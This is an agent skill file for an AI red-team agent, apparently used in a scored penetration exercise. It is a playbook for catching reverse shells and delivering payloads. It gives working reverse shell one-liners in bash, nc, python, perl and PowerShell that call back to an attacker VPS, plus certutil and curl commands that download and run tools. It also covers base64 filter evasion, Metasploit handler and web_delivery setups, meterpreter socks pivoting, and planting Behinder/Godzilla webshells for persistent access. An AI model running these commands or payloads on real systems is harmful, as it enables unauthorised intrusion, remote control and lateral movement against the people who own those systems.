---
name: shell-handler
description: "Reverse shells and payload delivery: start MSF/nc/socat listeners on the VPS to catch shells, or have the target pull payloads and land them"
whenToUse: "When you need an RCE/command execution to call back, deliver follow-up payloads, or turn one-shot command execution into an interactive session"
role: exploit
enabled: true
---

# Reverse shells and payload delivery (obtaining a callback session)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written into `$DSH_HOME/.env` on first use by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

**Command execution is not a session**. A one-shot `?cmd=whoami` only proves the hole exists and cannot be operated continuously. This skill turns "can execute commands"
into a **stable, interactive, reusable** callback session, and delivers follow-up payloads (shells, tunnels, scanners).

## Local infrastructure

| Item | Value |
| --- | --- |
| VPS | `$REDTEAM_VPS_HOST` (SSH port 22, private key `$DSH_HOME/redteam/toolkit/vps/id_rsa`) |
| Payload distribution | `http://$REDTEAM_VPS_HOST:9100/` (fscan/gogo/Behinder shell/Godzilla shell already synced) |
| Listener port range | `9000-9999` |
| Session management | `tmux` (listeners must run inside tmux, otherwise they die with the connection) |
| Local tools | `nc`, `socat`, `msfconsole` 6.5.3 (verified to include `exploit/multi/handler` and `exploit/multi/script/web_delivery`) |

Companion skills: `vps-reverse-shell` (concrete VPS login and listener operations), `webshell-toolkit` (landing Behinder/Godzilla shells).

## 1. Selection: when to use what

| Scenario | Use |
| --- | --- |
| **Temporary verification** (just run one command and read the output) | `nc -lvnp <port>` + a bash/python callback on the target; good enough, move on |
| **Long-term operation / file transfer / tunnelling** (**the workhorse**) | **MSF `multi/handler`** (auto-reconnect, upgradeable to meterpreter, can open socks) |
| **The target can only make HTTP(S) connections** | `web_delivery` (MSF generates a one-line command; the target pulls the payload itself) |
| **Windows target, needs stability** | MSF handler + `shell_to_meterpreter` upgrade |
| **Intranet traffic must be proxied back** | After getting a shell, do **not** proxy through the shell: land a WebShell and use `suo5-tunnel` (see that skill) |

## 2. MSF handler (recommended workhorse)

```bash
# 1) Start the listener inside tmux on the VPS (local or VPS, depending on the callback direction)
tmux new -s handler
msfconsole -q

msf6 > use exploit/multi/handler
msf6 > set payload linux/x64/meterpreter/reverse_tcp   # Windows: windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9001
msf6 > set ExitOnSession false      # key: do not exit when a session drops; keep waiting for reconnects
msf6 > exploit -j                    # listen in the background
```

**Confirm the port is free before starting the listener**: `ss -lntp | grep 9001`; the VPS security group must allow that port.

A complete one-shot delivery plus session capture example:
```bash
# Target side (assume a command execution point exists)
bash -c 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1'
# Use another variant when bash is unavailable (see the table below)
```

## 3. Reverse shell one-liners per language (pick by target environment)

```bash
# Linux - bash
bash -i >& /dev/tcp/<IP>/<PORT> 0>&1
# Linux - no bash (sh + nc)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP> <PORT> > /tmp/f
# Linux - python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",<PORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
# Linux - perl
perl -e 'use Socket;$i="<IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Windows - powershell (watch escaping and execution policy)
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<IP>',<PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
# Windows - download a payload with certutil then execute
certutil -urlcache -split -f http://$REDTEAM_VPS_HOST:9100/fscan.exe C:\Windows\Temp\f.exe && C:\Windows\Temp\f.exe -h 10.0.0.0/24
# Linux - download a payload with curl/wget
curl -s http://$REDTEAM_VPS_HOST:9100/gogo -o /tmp/gogo && chmod +x /tmp/gogo && /tmp/gogo -i 10.0.0.0/24 -m ss
```

**Encoding bypass**: when spaces/quotes in the command are blocked, base64-encode and decode on the target:
```bash
# Generate (locally)
echo -n 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1' | base64 -w0
# Execute on the target
echo <BASE64> | base64 -d | bash
```

## 4. MSF web_delivery (when only HTTP egress is possible)

```bash
msf6 > use exploit/multi/script/web_delivery
msf6 > set target 7              # 7 = Linux Python (run show targets first to see the list)
msf6 > set payload python/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9002
msf6 > exploit -j
# MSF prints a one-line command (of the form python -c "import urllib.request;..."),
# deliver it to the target's command execution point -> the target pulls the payload -> the session is established
```

## 5. Upgrading and maintaining

```bash
# Upgrade a shell to meterpreter (enables socks, file transfer, privilege escalation)
msf6 > sessions -l
msf6 > sessions -u <id>            # or use post/multi/manage/shell_to_meterpreter

# Open an intranet socks proxy through meterpreter
meterpreter > run autoroute -s 10.0.0.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > exploit -j
# After that, point proxychains at 127.0.0.1:1080 to reach the intranet
```
> WARNING on the scoring rule: **a proxy running only on your own VPS does not count as a tunnel**. Intranet targets reached through meterpreter autoroute count as
> `entry_kind=target-agent` (forwarded through a process already controlled on the target); when registering with `redteam_tunnel_add` you must state the target-side leg.

## 6. Discipline (mandatory)

1. **Listeners must run inside tmux**: an SSH disconnect kills the listener and the session is lost. `tmux new -s handler` / `tmux a -t handler`.
2. **Probe port usage first**, and open the VPS security group; do not run too many listeners on one machine at once (use the 9000-9999 range in order).
3. **A reverse shell is "the target connecting out"**: when egress is restricted, try HTTP(S) egress first (80/443/8080);
   if there is no egress at all, the only path is WebShell + tunnel (`suo5-tunnel`).
4. **Do not run payloads that restart services on production systems**; assess restart risk before privilege-escalation or kernel-exploit work.
5. **Sessions must be registered**: right after getting a shell, run `redteam_session_check` so later steps can use it; tunnel registration is covered by `redteam_tunnel_add`.

## 7. Output and persistence (mandatory)

1. **Score as soon as a callback session is obtained**: `redteam_score_hit` (`server-host` / `server-host`); `evidence` states "asset | shell type and privilege" (e.g. `10.0.0.5 | root shell (uid=0)`).
2. **Persist the session**: `redteam_access_add` (`method=reverse-shell`, recording `target`, `user`, `privilege`, listener address and port).
3. **Persist the tunnel** (if it is used to reach the intranet): `redteam_tunnel_add`, where `entry_kind` must state the target-side leg
   (`target-outbound`=target calls back / target runs an frp client, `target-http`=suo5 through the target WebShell, `target-agent`=forwarded through a process already controlled on the target),
   then verify connectivity for real with `redteam_session_check`.
4. `redteam_chain_add` for each key action: `stage_code=internet` (obtaining access from the internet side) / `boundary` (building the tunnel) / `internal`;
   `tool` holds **the literal command text** (including the complete reverse shell command or MSF configuration), `result` holds the output summary (e.g. `uid=0(root) gid=0(root)`).
5. **Deliver a reusable entry point to the operator**: prefer landing a **Behinder/Godzilla shell** (skill `webshell-toolkit`) so the operator can connect from the console;
   for a temporary reverse session, state "this is a one-shot session, not a delivery entry point".
